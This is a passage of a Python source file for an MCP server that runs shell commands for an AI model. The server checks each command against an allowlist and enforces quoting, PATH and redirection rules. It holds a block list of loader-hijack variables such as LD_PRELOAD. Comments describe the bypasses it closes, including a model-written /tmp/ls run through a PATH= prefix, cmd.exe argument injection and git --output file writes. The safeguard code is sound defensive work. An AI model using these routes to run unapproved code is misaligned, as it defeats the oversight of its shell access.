#!/usr/bin/env python3
"""
MCP server that provides shell command execution functionality.
"""

import asyncio
import functools
import json
import subprocess
import sys
import os
import re
import glob
import time
import signal
import shlex
import shutil
from typing import Dict, Any, Optional
from contextvars import ContextVar

_IS_WINDOWS = sys.platform == 'win32'

# cmd.exe parses the command line of a .bat/.cmd file (npm, npx) again, and
# subprocess does not escape for it, so an argument containing one of these
# could run a command the allowlist never saw.
_BATCH_UNSAFE_CHARS = re.compile(r'["%&<>^|\r\n]')

# Shell keywords that begin compound constructs requiring a shell interpreter
# '{' begins a brace group ({ cmd; }); it is only ever a standalone first
# token in group syntax (brace expansion like {a,b} or ${VAR} never appears
# as a bare first word), so routing it to the compound-body validator is safe.
_COMPOUND_STARTERS = frozenset({'for', 'while', 'until', 'if', 'case', 'select', '{'})

# All shell keywords (structural tokens that are never standalone executables)
_SHELL_KEYWORDS = frozenset({
    'for', 'while', 'until', 'if', 'then', 'else', 'elif', 'fi',
    'do', 'done', 'case', 'esac', 'in', 'select',
    'function', 'return', 'break', 'continue',
    # Brace-group delimiters — grouped commands: { cmd1; cmd2; }
    '{', '}',
})

# Environment-variable assignments that may legitimately appear as a
# command prefix (e.g. ``FOO=bar make``).  These names are blocked
# because they can hijack dynamic loading or auditing to inject
# arbitrary code into otherwise-allowed binaries.
_BLOCKED_ENV_PREFIXES = frozenset({
    'LD_PRELOAD', 'LD_AUDIT', 'LD_LIBRARY_PATH',
    'DYLD_INSERT_LIBRARIES', 'DYLD_LIBRARY_PATH',
    'DYLD_FALLBACK_LIBRARY_PATH',
})

# Matches a single ``NAME=value`` token at the start of a command, where
# value is unquoted/quoted/empty.  Used to peel env prefixes off both
# the validation string and the tokenized argv.
_ENV_ASSIGN_RE = re.compile(r'^([A-Za-z_][A-Za-z0-9_]*)=')

# Keys in ``safe_command_patterns`` that label STRUCTURAL patterns rather
# than invokable commands: "any allowed command piped into another", and
# "find -exec running an allowed command".  Surfacing them in a permission
# description invites the model to type ``find_exec`` as though it were a
# program.  Defined once here because two call sites previously kept their
# own copies, and a key added to one but not the other silently reappears
# as a leak.
META_PATTERN_KEYS = frozenset({'piped_commands', 'find_exec'})


# Evidence-ledger scope for the current request (design/evidence-ledger.md,
# Write paths).  The parent attaches ``_ledger_scope`` = {url, token} to a
# shell call; the request handler parks it here and _clean_child_env adds
# ZIYA_LEDGER_URL / ZIYA_LEDGER_SCOPE to every child it spawns.  A
# ContextVar, as the task scope is, so concurrent requests never see each
# other's token (each request runs as its own task; to_thread copies it).
_LEDGER_SCOPE: ContextVar[Optional[dict]] = ContextVar('shell_ledger_scope', default=None)


def _ledger_env() -> dict:
    """Ledger scope and the owner's cache directory (spec §6.2) for a child.

    The cache directory is created (0700) here, at spawn, the first time an
    owner's command runs.  Never raises.
    """
    scope = _LEDGER_SCOPE.get()
    if not isinstance(scope, dict):
        return {}
    out = {}
    if scope.get('url') and scope.get('token'):
        out = {'ZIYA_LEDGER_URL': str(scope['url']), 'ZIYA_LEDGER_SCOPE': str(scope['token'])}
        if scope.get('dataset_url'):
            # The dataset interface shares the token (design/dataset-reuse.md §11).
            out['ZIYA_DATASET_URL'] = str(scope['dataset_url'])
    if scope.get('cache_dir') and scope.get('cache_owner'):
        try:
            os.makedirs(str(scope['cache_dir']), mode=0o700, exist_ok=True)
            out['ZIYA_CACHE_DIR'] = str(scope['cache_dir'])
            out['ZIYA_CACHE_OWNER'] = str(scope['cache_owner'])
        except OSError:
            pass
    return out


def _clean_child_env(extra: dict | None = None) -> dict:
    """Return a copy of os.environ safe to hand to child processes.

    macOS injects the ``Malloc*`` debug-allocator variables
    (``MallocStackLogging``, ``MallocScribble``, ``MallocGuardEdges``, …)
    into a process's environment when it is launched under Xcode,
    Instruments, the ``leaks``/``malloc_history`` tools, or a
    debugger-attached IDE terminal.  Children inherit them and the
    allocator prints noisy warnings on startup/teardown such as
    "MallocStackLogging: can't turn off malloc stack logging because it
    was not enabled."  We never set these ourselves, so strip the whole
    family from the environment passed to children; this is cosmetic and
    does not affect any command's behavior.  ``extra`` (peeled
    ``VAR=value`` prefixes / pipeline-local vars) is applied last.
    """
    env = {k: v for k, v in os.environ.items() if not k.startswith('Malloc')}
    env.update(_ledger_env())
    if env.get('ZIYA_DATASET_URL'):
        try:
            from app.utils.dataset_api import with_client_path
            with_client_path(env)
        except Exception:  # noqa: BLE001 -- the client is a convenience
            pass
    usr_bin = _git_usr_bin()
    if usr_bin:
        env['PATH'] = usr_bin + os.pathsep + env.get('PATH', '')
    if extra:
        env.update(extra)
    return env


@functools.lru_cache(maxsize=None)
def _git_usr_bin() -> Optional[str]:
    """Return Git for Windows' ``usr\\bin`` directory on Windows, else None.

    Allowed commands are POSIX tools run without a shell, and Windows has
    none of them; Git for Windows ships them (plus ``sh``) in ``usr\\bin``.
    Children get it first on PATH, the order Git Bash uses, because two of
    them (find, sort) also name unrelated System32 programs.
    """
    if not _IS_WINDOWS:
        return None
    roots = []
    git = resolve_executable('git')
    if os.path.isabs(git):
        # git.exe lives in Git\cmd, Git\bin or Git\mingw64\bin
        git_dir = os.path.dirname(os.path.realpath(git))
        roots += [os.path.dirname(git_dir), os.path.dirname(os.path.dirname(git_dir))]
    # Default machine-wide and per-user install locations
    if os.environ.get('ProgramFiles'):
        roots.append(os.path.join(os.environ['ProgramFiles'], 'Git'))
    if os.environ.get('LOCALAPPDATA'):
        roots.append(os.path.join(os.environ['LOCALAPPDATA'], 'Programs', 'Git'))
    for root in roots:
        usr_bin = os.path.join(root, 'usr', 'bin')
        if os.path.isfile(os.path.join(usr_bin, 'sh.exe')):
            return usr_bin
    return None


def _windows_executable(argv: list, env: dict) -> list:
    """Resolve argv[0] through *env*'s PATH, as a shell would.

    CreateProcess searches System32 before PATH and finds only ``.exe``
    files, so ``find`` would run System32\\find.exe and ``npm`` (npm.cmd)
    would not be found at all.
    """
    command = resolve_executable(argv[0], env.get('PATH'))
    if command.lower().endswith(('.bat', '.cmd')) and any(
            _BATCH_UNSAFE_CHARS.search(arg) for arg in argv[1:]):
        raise ValueError(
            f"{argv[0]} is a batch file on Windows; its arguments cannot "
            "contain any of: \" % & < > ^ | or a newline"
        )
    return [command, *argv[1:]]


def _windows_note() -> str:
    """Tool-description caveats for Windows; empty elsewhere."""
    if not _IS_WINDOWS:
        return ""
    if _git_usr_bin() is None:
        return (". On this Windows host most of these commands are unavailable: "
                "they come from Git for Windows, which was not found")
    return (". This Windows host is not PowerShell or cmd.exe: cmdlets and cmd "
            "builtins (dir, type, copy) do not exist. The POSIX commands come "
            "from Git for Windows. As in bash, an unquoted backslash is an "
            "escape: write paths as C:/Users/... or quote them")


# Allowlist entries that are shell syntax, or that the executor answers
# in-process, rather than files on PATH.
_NOT_EXECUTABLES = _SHELL_KEYWORDS | {'cd', 'read', '[[', ']]', ']'}


def _command_word(entry: str) -> str:
    """The command word of an allowlist entry (``npx jest`` -> ``npx``)."""
    return entry.split(None, 1)[0] if entry.strip() else ''


def _missing_commands(commands) -> frozenset:
    """Command words of *commands* with no executable on the child's PATH.

    Used on Windows, where which POSIX tools exist depends on the Git
    distribution: the full installer has no lsof, dig or bc, and MinGit
    (bundled with other tools) also drops df, du, id, stat, seq, tee and
    more.  The answer is read from PATH instead of being kept as a list.
    """
    path = _clean_child_env().get('PATH')
    words = {_command_word(c) for c in commands} - _NOT_EXECUTABLES - {''}
    return frozenset(
        w for w in words if not os.path.isabs(resolve_executable(w, path)))


def _shell_path(path: str) -> str:
    """Return *path* in the form the shell reports it: '/' separators on Windows.

    Expanded variables are tokenized like typed input, where a backslash is
    an escape, so ``$PWD`` holding C:\\Users\\me would arrive as C:Usersme.
    Windows, native programs and Git's tools all accept C:/Users/me.
    """
    return path.replace('\\', '/') if _IS_WINDOWS else path


def _decode_output(data: Optional[bytes]) -> Optional[str]:
    """Decode child output as UTF-8 with the newline translation of text mode."""
    if data is None:
        return None
    return data.decode('utf-8', errors='replace').replace('\r\n', '\n').replace('\r', '\n')


if _IS_WINDOWS:
    import ctypes
    from ctypes import wintypes

    _kernel32 = ctypes.WinDLL('kernel32', use_last_error=True)
    _kernel32.CreateJobObjectW.restype = wintypes.HANDLE
    _kernel32.CreateJobObjectW.argtypes = (wintypes.LPVOID, wintypes.LPCWSTR)
    _kernel32.OpenProcess.restype = wintypes.HANDLE
    _kernel32.OpenProcess.argtypes = (wintypes.DWORD, wintypes.BOOL, wintypes.DWORD)
    _kernel32.AssignProcessToJobObject.argtypes = (wintypes.HANDLE, wintypes.HANDLE)
    _kernel32.TerminateJobObject.argtypes = (wintypes.HANDLE, wintypes.UINT)
    _kernel32.CloseHandle.argtypes = (wintypes.HANDLE,)
    _PROCESS_SET_QUOTA_AND_TERMINATE = 0x0100 | 0x0001


def _windows_job(proc: subprocess.Popen) -> Optional[int]:
    """Put *proc* in a new job object and return its handle, or None.

    Windows has no process groups.  Processes that a job member starts
    join the job, so terminating it reaches the whole tree; ``taskkill /T``
    follows parent PIDs instead, which MSYS programs (Git's sh, used for
    compound commands) break when they fork and exec.
    """
    job = _kernel32.CreateJobObjectW(None, None)
    if not job:
        return None
    process = _kernel32.OpenProcess(_PROCESS_SET_QUOTA_AND_TERMINATE, False, proc.pid)
    assigned = bool(process) and bool(_kernel32.AssignProcessToJobObject(job, process))
    if process:
        _kernel32.CloseHandle(process)
    if not assigned:
        _kernel32.CloseHandle(job)
        return None
    return job


def _kill_process_group(proc: subprocess.Popen, job: Optional[int] = None) -> None:
    """Kill *proc* and everything it started (see _popen_group)."""
    if _IS_WINDOWS:
        if job:
            _kernel32.TerminateJobObject(job, 1)
        else:
            subprocess.run(
                ['taskkill', '/F', '/T', '/PID', str(proc.pid)],
                stdin=subprocess.DEVNULL,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
        return
    try:
        os.killpg(proc.pid, signal.SIGKILL)
    except (ProcessLookupError, PermissionError):
        # Group already gone, or a setuid grandchild we can't signal.
        pass


def _popen_group(argv: list, timeout: float, cwd: Optional[str],
                 env: Optional[dict] = None, input_data: Optional[str] = None,
                 stdout=subprocess.PIPE, stderr=subprocess.PIPE) -> subprocess.CompletedProcess:
    """Run *argv* in its own process group, killing the whole group on timeout.

    This server is a single-threaded request loop: while a command runs,
    no other request is serviced.  ``subprocess.run`` blocks until the
    stdout/stderr pipes reach EOF — and on timeout it kills only the
    direct child, then drains the pipes with a ``communicate()`` that has
    NO timeout.  A grandchild (backgrounded process, or anything spawned
    by the child) inherits the pipe write-ends, survives the kill, and
    wedges that drain — and therefore the whole server — until it happens
    to exit.  Running the child in a new session lets us kill the entire
    process group on timeout so the pipes close and the server recovers
    immediately.

    Output is decoded here rather than with ``text=True``, which uses the
    locale encoding (cp1252 on Windows) and, on Windows, would also turn
    every ``\\n`` of piped *input_data* into ``\\r\\n``.
    """
    # A child that reads PWD from its environment (rather than calling
    # getcwd) must see the directory it actually runs in, not the one
    # this server process was launched from.  Callers that build their
    # own env are responsible for PWD themselves (an explicit
    # ``PWD=x cmd`` prefix must win, as in a shell).
    if env is None:
        env = _clean_child_env({'PWD': cwd} if cwd else None)
    if _IS_WINDOWS:
        argv = _windows_executable(argv, env)
    proc = subprocess.Popen(
        argv,
        # stdin=DEVNULL unless we're feeding pipe data: our stdin is the
        # parent's JSON-RPC pipe and must never leak to children.
        stdin=subprocess.PIPE if input_data is not None else subprocess.DEVNULL,
        stdout=stdout,
        stderr=stderr,
        env=env,
        cwd=cwd,
        start_new_session=True,
    )
    job = _windows_job(proc) if _IS_WINDOWS else None
    try:
        out, err = proc.communicate(
            input=input_data.encode('utf-8') if input_data is not None else None,
            timeout=timeout,
        )
    except subprocess.TimeoutExpired as exc:
        _kill_process_group(proc, job)
        try:
            # Reap the child and drain pipes; with the group dead this
            # returns promptly.  Bounded as a last-resort safety net.
            out, err = proc.communicate(timeout=5)
            # communicate() returns the complete capture, including bytes
            # already attached to the exception. Replace, never append.
            exc.output, exc.stderr = out, err
        except subprocess.TimeoutExpired as drain:
            if drain.output is not None:
                exc.output = drain.output
            if drain.stderr is not None:
                exc.stderr = drain.stderr
            proc.kill()
        except Exception:
            proc.kill()
        raise
    finally:
        if job:
            _kernel32.CloseHandle(job)
    return subprocess.CompletedProcess(
        proc.args, proc.returncode, _decode_output(out), _decode_output(err))


def _run_sh_group(command: str, timeout: float, cwd: Optional[str]) -> subprocess.CompletedProcess:
    """Run *command* via ``sh -c`` in its own process group (see _popen_group)."""
    return _popen_group(['sh', '-c', command], timeout, cwd)


# Read-only ``git tag``. A bare operand (``git tag v1.0``) CREATES a tag, so
# a pattern that only refuses known mutating flags cannot express "read-only";
# this one admits only the listing/verification grammar instead. Operands are
# accepted only when an option that implies ``--list`` (git-tag(1)) or
# ``--verify`` is present, where they are patterns or tag names to read.
_GIT_TAG_LIST_OPTS = (
    r"-l|--list|-n\d*|--contains|--no-contains|--points-at|--merged"
    r"|--no-merged|--sort(?:=\S*)?|--format(?:=\S*)?|-v|--verify"
)
# Display-only options: valid alone (they list), but they do not imply
# ``--list``, so ``git tag --column v1.0`` would still create ``v1.0``.
_GIT_TAG_DISPLAY_OPTS = (
    r"-i|--ignore-case|--column(?:=\S*)?|--no-column|--color(?:=\S*)?"
    r"|--no-color|--omit-empty"
)
_GIT_TAG_OPERAND = r"""'[^']*'|"[^"]*"|[^\s'"-]\S*"""
GIT_TAG_READ_ONLY_PATTERN = (
    rf"^git\s+tag(?:(?:\s+(?:{_GIT_TAG_DISPLAY_OPTS}))*"
    rf"|(?=(?:\s+\S+)*\s+(?:{_GIT_TAG_LIST_OPTS})(?:\s|$))"
    rf"(?:\s+(?:{_GIT_TAG_LIST_OPTS}|{_GIT_TAG_DISPLAY_OPTS}|{_GIT_TAG_OPERAND}))+)\s*$"
)

# ``--output=<file>`` is a diff/revision option honoured by diff, log, show,
# whatchanged, rev-list, shortlog, reflog, blame and ``stash list``: each
# writes (or overwrites) an arbitrary path, untracked files included.  Git
# accepts neither abbreviations nor a short form, so rejecting the literal
# ``--output`` (not followed by ``-``, which keeps ``--output-indicator-*``)
# anywhere in the segment closes it -- quoted forms included.  Collateral: a
# grep/--grep pattern containing ``--output`` is refused too.  Probed
# 2026-09-25; tests/test_shell_git_no_output_file.py.
_GIT_NO_OUTPUT_FILE = r"(?!.*--output(?!-))"


def _refuse_output_file(pattern: str) -> str:
    """Prefix a safe-tier git pattern with the ``--output`` refusal."""
    body = pattern[1:] if pattern.startswith("^") else pattern
    return "^" + _GIT_NO_OUTPUT_FILE + body


def _consume_assignment_with_subst(segment: str) -> str | None:
    """Consume a full VAR=$(...) or VAR="$(...)" token from *segment*.

    shlex.split doesn't understand $() as a grouping construct, so it
    incorrectly splits `VAR=$(cmd arg1 arg2)` into multiple tokens.
    This helper manually tracks parenthesis depth (respecting quotes)
    to find the true boundary of the assignment.

    Returns the full raw token (e.g. 'f=$(find . | head -1)') or None
    if the structure can't be parsed.
    """
    eq_pos = segment.index('=')
    i = eq_pos + 1
    # Skip optional leading double-quote: VAR="$(...)"
    has_outer_dquote = i < len(segment) and segment[i] == '"'
    if has_outer_dquote:
        i += 1
    if i + 1 >= len(segment) or segment[i:i+2] != '$(':
        return None
    paren_depth = 0
    in_sq = False
    in_dq = False
    while i < len(segment):
        ch = segment[i]
        if ch == '\\' and i + 1 < len(segment) and not in_sq:
            i += 2
            continue
        if ch == "'" and not in_dq:
            in_sq = not in_sq
        elif ch == '"' and not in_sq:
            in_dq = not in_dq
        elif not in_sq and not in_dq:
            if ch == '(' and i > 0 and segment[i-1] == '$':
                paren_depth += 1
            elif ch == '(' and paren_depth > 0:
                paren_depth += 1
            elif ch == ')' and paren_depth > 0:
                paren_depth -= 1
                if paren_depth == 0:
                    end = i + 1
                    if has_outer_dquote and end < len(segment) and segment[end] == '"':
                        end += 1
                    return segment[:end]
        i += 1
    return None  # unbalanced parens


# Placeholders for an escaped ``$`` / backtick, carried through variable
# expansion and ``shlex.split`` and restored per token afterwards.  Private-use
# code points: not shell syntax, not glob metacharacters, not valid in a
# variable name.
_ESC_DOLLAR = "\ue000"
_ESC_BACKTICK = "\ue001"


def _protect_escaped_expansions(segment: str) -> str:
    """Replace ``\\$`` and ``\\``` (outside single quotes) with placeholders.

    Inside double quotes bash removes the backslash before exactly ``$``,
    backtick, ``"`` and ``\\``.  ``shlex.split`` applies that rule only to
    ``"`` and ``\\``, so ``"FROM \\`tbl\\`"`` reached the program with the
    backslashes intact (a SQL quoted identifier arrived as ``\\`tbl\\```).
    And the quote-naive ``_expand_vars`` / ``_expand_special_params`` passes
    run BEFORE tokenizing, so ``"\\$HOME"`` was expanded instead of delivered
    as the literal ``$HOME``.  Swapping the pair for a placeholder first makes
    both passes blind to it; ``_restore_escaped_expansions`` puts the bare
    character back once the token exists.  Unquoted ``\\$`` / ``\\``` get the
    same treatment, which agrees with what shlex would have produced.  Inside
    single quotes a backslash is literal and is left alone.
    """
    out = []
    i, n = 0, len(segment)
    in_sq = in_dq = False
    while i < n:
        ch = segment[i]
        if ch == '\\' and not in_sq and i + 1 < n:
            nxt = segment[i + 1]
            if nxt == '$':
                out.append(_ESC_DOLLAR)
            elif nxt == '`':
                out.append(_ESC_BACKTICK)
            else:
                out.append(ch + nxt)
            i += 2
            continue
        if ch == "'" and not in_dq:
            in_sq = not in_sq
        elif ch == '"' and not in_sq:
            in_dq = not in_dq
        out.append(ch)
        i += 1
    return "".join(out)


def _restore_escaped_expansions(token: str) -> str:
    return token.replace(_ESC_DOLLAR, '$').replace(_ESC_BACKTICK, '`')


def _consume_raw_word(segment: str) -> str:
    """Return the raw span of the first whitespace-delimited word in *segment*.

    Unlike ``shlex.split``, this preserves quote characters and the exact
    source bytes, so the returned length can be used to slice the *raw*
    string.  Whitespace inside single or double quotes does not terminate
    the word; outside single quotes a backslash escapes the next character
    (so ``\\ `` and ``\\"`` stay part of the word).  Used by
    ``_peel_env_prefix`` to consume a full ``NAME=value`` token without the
    quote-stripping length mismatch that ``shlex`` introduces.
    """
    i = 0
    n = len(segment)
    in_sq = in_dq = False
    while i < n:
        ch = segment[i]
        if ch == '\\' and not in_sq and i + 1 < n:
            i += 2
            continue
        if ch == "'" and not in_dq:
            in_sq = not in_sq
        elif ch == '"' and not in_sq:
            in_dq = not in_dq
        elif ch.isspace() and not in_sq and not in_dq:
            break
        i += 1
    return segment[:i]


def _split_raw_words(segment: str) -> list:
    """Split *segment* into raw whitespace-delimited words, quotes intact.

    Breaks where ``shlex.split`` breaks, but returns the *source* text of
    each word instead of its unquoted value, so a caller can still ask
    whether a character was quoted -- the information ``shlex`` destroys.
    """
    words = []
    i, n = 0, len(segment)
    while i < n:
        if segment[i].isspace():
            i += 1
            continue
        raw = _consume_raw_word(segment[i:])
        if not raw:
            break
        words.append(raw)
        i += len(raw)
    return words


def _is_path_offering(word: str) -> bool:
    """Whether *word* is an executable file in a directory PATH lists."""
    if not (os.path.isfile(word) and os.access(word, os.X_OK)):
        return False
    here = os.path.realpath(os.path.dirname(word))
    return any(os.path.isabs(d) and os.path.realpath(d) == here
               for d in os.environ.get('PATH', '').split(os.pathsep) if d)


def _normalize_command_word(segment: str, untrusted=None) -> tuple:
    """Unquote a segment's command word for allowlist matching.

    Returns ``(segment_for_matching, display_word)``.  Patterns anchor on
    the literal first word, so ``"ls" -la`` and ``/bin/ls -la`` were refused
    although ``ls`` is allowlisted.  The word is unquoted, and an absolute
    path is reduced to its basename ONLY when it is a file PATH offers under
    that name: the one PATH lookup picks, or the same name in another PATH
    directory (``/opt/homebrew/bin/python3`` when a pyenv ``python3`` comes
    first).  ``/tmp/ls`` (a script the model could have written) is not
    ``ls``: /tmp is not on PATH, and ``untrusted(path)`` -- the caller's
    "the write policy lets the model write this file" -- excludes a PATH
    directory that is.  A word containing an expansion or glob is left
    as is -- its value is not known here.  A path that keeps whitespace after
    unquoting is not substituted (later checks split on spaces); only the
    display word changes, so a refusal names the whole path.

    Matching only: execution still runs the original text, which resolves
    to the same file.
    """
    lead = len(segment) - len(segment.lstrip())
    body = segment[lead:]
    raw = _consume_raw_word(body)
    if not raw or any(c in raw for c in '$`*?['):
        return segment, raw
    try:
        parts = shlex.split(raw)
    except ValueError:
        return segment, raw
    if len(parts) != 1 or not parts[0]:
        return segment, raw
    word = parts[0]
    if os.path.isabs(word):
        base = os.path.basename(word)
        found = shutil.which(base) if base else None
        if found and os.path.realpath(found) == os.path.realpath(word):
            word = base
        elif base and _is_path_offering(word) and not (untrusted and untrusted(word)):
            word = base
    if word == raw or any(ch.isspace() for ch in word):
        return segment, word
    return segment[:lead] + word + body[len(raw):], word


def _env_prefix_denial(segment: str, env: dict) -> str:
    """Refuse a ``PATH=`` prefix that would change which file runs.

    The allowlist matches the command word, but the child resolves it
    through the prefixed PATH: ``PATH=/tmp ls`` ran a model-written
    /tmp/ls as ``ls``.  Allowed only when the prefixed PATH resolves the
    word to the same file the normal PATH does, so the usual prepend
    (``PATH=/opt/x:$PATH ls`` with no /opt/x/ls) keeps working.  ``$PATH``
    / ``${PATH}`` expand to the current PATH; any other expansion makes the
    value unknowable and is refused.  ``segment`` is the text after the
    peeled assignments; ``env`` the assignments.  Returns "" when fine.
    """
    if 'PATH' not in env:
        return ""
    raw = _consume_raw_word(segment.lstrip())
    try:
        parts = shlex.split(raw) if raw else []
    except ValueError:
        parts = []
    word = parts[0] if len(parts) == 1 else ""
    if not word or '/' in word:
        return ""  # no command, or a path: PATH lookup is not used
    current = os.environ.get('PATH', '')
    value = re.sub(r'\$\{PATH\}|\$PATH(?![A-Za-z0-9_])', lambda _m: current, env['PATH'])
    if '$' in value or '`' in value:
        return ("a PATH= prefix must be literal (optionally with $PATH): "
                "its value cannot be verified")
    new = shutil.which(word, path=value)
    if new is None:
        return ""
    old = shutil.which(word)
    if old and os.path.realpath(old) == os.path.realpath(new):
        return ""
    return f"PATH= prefix would run '{new}' as '{word}', not the allowlisted command"


# Builtins that can write a variable whose NAME is computed at run time
# (``read "$V"``, ``printf -v "$V"``), and IFS, which changes how an unquoted
# ``$P`` is split.  A command using any of them gets no command-word
# variable resolution (_literal_command_vars).
_VAR_WRITER_RE = re.compile(
    r'(?<![\w$-])(?:read|getopts|declare|typeset|local|export|readonly|unset|eval|'
    r'source|mapfile|readarray|trap|IFS)(?![\w-])|\bprintf\s+-v\b')
# ``${V:=x}`` / ``${!V=x}`` assign from inside an expansion.
_BRACE_ASSIGN_RE = re.compile(r'\$\{[^}]*=')
# A value that is one word however it is expanded: nothing to split, glob,
# expand or unquote.
_LITERAL_VAR_VALUE_RE = re.compile(r'[A-Za-z0-9_@%+:,./-]+')
_COMMAND_VAR_WORD_RE = re.compile(
    r'(")?\$(?:([A-Za-z_][A-Za-z0-9_]*)|\{([A-Za-z_][A-Za-z0-9_]*)\})(?(1)")')


def _has_unquoted_char(raw: str, chars: str) -> bool:
    """Whether *raw* contains one of *chars* outside quotes and unescaped."""
    i, n = 0, len(raw)
    in_sq = in_dq = False
    while i < n:
        ch = raw[i]
        if ch == '\\' and not in_sq and i + 1 < n:
            i += 2
            continue
        if ch == "'" and not in_dq:
            in_sq = not in_sq
        elif ch == '"' and not in_sq:
            in_dq = not in_dq
        elif not in_sq and not in_dq and ch in chars:
            return True
        i += 1
    return False


def _resolve_command_var(segment: str, cmd_vars: dict) -> str:
    """Replace a command word that is exactly ``$P`` / ``${P}`` / ``"$P"``.

    ``cmd_vars`` comes from ``ShellServer._literal_command_vars``: names
    whose value at every use is a known literal word.  The result is what
    the allowlist, the PATH= check and the aws/curl/IaC guards then judge;
    execution still runs the original text.  Anything else (an unknown
    name, ``$P/bin/x``, ``'$P'``) is returned unchanged and refused as an
    unresolved ``$`` word, as before.
    """
    if not cmd_vars:
        return segment
    lead = len(segment) - len(segment.lstrip())
    body = segment[lead:]
    raw = _consume_raw_word(body)
    m = _COMMAND_VAR_WORD_RE.fullmatch(raw)
    name = (m.group(2) or m.group(3)) if m else None
    if name not in cmd_vars:
        return segment
    return segment[:lead] + cmd_vars[name] + body[len(raw):]


def _unquoted_redirect_words(segment: str) -> list:
    """Return the unquoted values of words that truly begin a redirection.

    A redirection operator is an operator only when it is unquoted, so a
    word qualifies only if its raw text starts with ``>`` (optionally after
    one fd digit): ``>x`` is an operator, ``">x"`` is data.  This matches
    how ``write_policy._redirection`` reads the same command, which is the
    point -- the validator and the executor must agree on what a
    redirection is, or the executor performs writes nobody approved.

    The values returned are what ``shlex.split`` will yield for those
    words, so a caller can re-identify them in a token list whose quotes
    have already been stripped.
    """
    out = []
    for raw in _split_raw_words(segment):
        j = 1 if raw[:1] in ('1', '2') else 0
        if raw[j:j + 1] != '>':
            continue
        try:
            parts = shlex.split(raw)
        except ValueError:
            parts = []
        out.append(parts[0] if len(parts) == 1 else raw)
    return out


_GLOB_METACHARS = ('*', '?', '[')


def _has_unquoted_glob(raw: str) -> bool:
    """Whether *raw* contains a glob metacharacter OUTSIDE quotes.

    ``shlex.split`` strips quotes, so by the time a token exists a quoted
    ``'*.json'`` is indistinguishable from a bare ``*.json`` -- and globbing
    the former silently replaces a literal argument with a directory
    listing.  That is how ``find . -name '*.json'`` came to be invoked with
    two expanded filenames in place of the pattern, and why ``rm '*.txt'``
    in a writable path would delete every matching file instead of the one
    literally named ``*.txt``.

    Mirrors bash: a metacharacter is an operator only when unquoted, and
    single quotes, double quotes and a backslash each suppress it.
    Deliberately a per-WORD verdict rather than per-character, so a word
    mixing quoted and unquoted metacharacters (``a"*"b*``) is globbed on its
    fully-unquoted value.  Bash would treat the quoted star as literal;
    matching that needs a partially-escaped pattern, and the construct does
    not occur in practice.
    """
    i, n = 0, len(raw)
    in_sq = in_dq = False
    while i < n:
        ch = raw[i]
        if ch == '\\' and not in_sq and i + 1 < n:
            # Escaped: the next character is literal, never a metacharacter.
            i += 2
            continue
        if ch == "'" and not in_dq:
            in_sq = not in_sq
        elif ch == '"' and not in_sq:
            in_dq = not in_dq
        elif not in_sq and not in_dq and ch in _GLOB_METACHARS:
            return True
        i += 1
    return False


def _find_substitution_spans(command: str) -> list:
    """Return outermost command-substitution spans in *command*.

    Each element is ``(start, end, body, kind)`` where ``start``/``end`` are
    the half-open index range of the whole substitution token in *command*
    (``$(...)`` including the ``$(`` and ``)``, or `` `...` `` including both
    backticks), ``body`` is the inner command text, and ``kind`` is
    ``'dollar'`` or ``'backtick'``.

    This is the single quote- and nesting-aware walker shared by
    ``_extract_command_substitutions`` (validation) and
    ``_resolve_substitutions`` (execution), so the set of spans the validator
    checks is exactly the set the resolver runs.  Bash semantics:
      - inside single quotes nothing is a substitution;
      - ``$( )`` nesting is balanced by depth, ignoring ``)`` inside quotes;
      - backticks do not nest and are literal inside single quotes;
      - backslash escapes the next char except inside single quotes.
    Only outermost spans are returned; nested substitutions live inside
    ``body`` and are handled by the caller (re-validated or recursively
    resolved).
    """
    spans = []
    i = 0
    n = len(command)
    in_sq = in_dq = False
    while i < n:
        ch = command[i]
        if ch == '\\' and not in_sq and i + 1 < n:
            i += 2
            continue
        if ch == "'" and not in_dq:
            in_sq = not in_sq
            i += 1
            continue
        if ch == '"' and not in_sq:
            in_dq = not in_dq
            i += 1
            continue
        if not in_sq and ch == '$' and i + 1 < n and command[i + 1] == '(':
            depth = 0
            j = i + 1  # positioned at '('
            # $((expr)) is arithmetic expansion, not command substitution.
            # Skip the whole token without recording a span so the body
            # (e.g. "ln-1" from "$((ln-1))") is never validated as a command.
            if i + 2 < n and command[i + 2] == '(':
                while j < n:
                    c = command[j]
                    if c == '(':
                        depth += 1
                    elif c == ')':
                        depth -= 1
                        if depth == 0:
                            break
                    j += 1
                i = j + 1
                continue
            start_body = i + 2
            s_sq = s_dq = False
            while j < n:
                c = command[j]
                if c == '\\' and not s_sq and j + 1 < n:
                    j += 2
                    continue
                if c == "'" and not s_dq:
                    s_sq = not s_sq
                elif c == '"' and not s_sq:
                    s_dq = not s_dq
                elif not s_sq and not s_dq:
                    if c == '(':
                        depth += 1
                    elif c == ')':
                        depth -= 1
                        if depth == 0:
                            spans.append((i, j + 1, command[start_body:j], 'dollar'))
                            break
                j += 1
            i = j + 1
            continue
        if not in_sq and ch == '`':
            j = i + 1
            start_body = i + 1
            while j < n:
                c = command[j]
                if c == '\\' and j + 1 < n:
                    j += 2
                    continue
                if c == '`':
                    spans.append((i, j + 1, command[start_body:j], 'backtick'))
                    break
                j += 1
            i = j + 1
            continue
        i += 1
    return spans


_VAR_REF_RE = re.compile(
    r'\$(?:([A-Za-z_][A-Za-z0-9_]*)|\{([A-Za-z_][A-Za-z0-9_]*)\})')


def _substitute_literal_vars(text: str, values: dict) -> str:
    """Replace ``$NAME`` / ``${NAME}`` in *text* with a known literal value.

    *values* comes from ``ShellServer._literal_command_vars``: every value
    is one literal word, so the result tokenizes exactly as the shell's
    expansion would.  A reference is left alone where the shell would not
    expand it: inside single quotes, after a backslash, and in ``$$NAME``
    (the PID followed by text).  Command-substitution bodies are copied
    unchanged: quoting starts over inside ``$(...)``, so the caller
    substitutes each body separately.
    """
    if not values or '$' not in text:
        return text
    bodies = {s: e for s, e, _body, _kind in _find_substitution_spans(text)}
    out = []
    i, n = 0, len(text)
    in_sq = in_dq = False
    while i < n:
        ch = text[i]
        if in_sq:
            in_sq = ch != "'"
        elif i in bodies:
            out.append(text[i:bodies[i]])
            i = bodies[i]
            continue
        elif ch == '\\' and i + 1 < n:
            out.append(text[i:i + 2])
            i += 2
            continue
        elif ch == "'" and not in_dq:
            in_sq = True
        elif ch == '"':
            in_dq = not in_dq
        elif ch == '$':
            if text.startswith('$$', i):
                out.append('$$')
                i += 2
                continue
            m = _VAR_REF_RE.match(text, i)
            name = (m.group(1) or m.group(2)) if m else None
            if name in values:
                out.append(values[name])
                i = m.end()
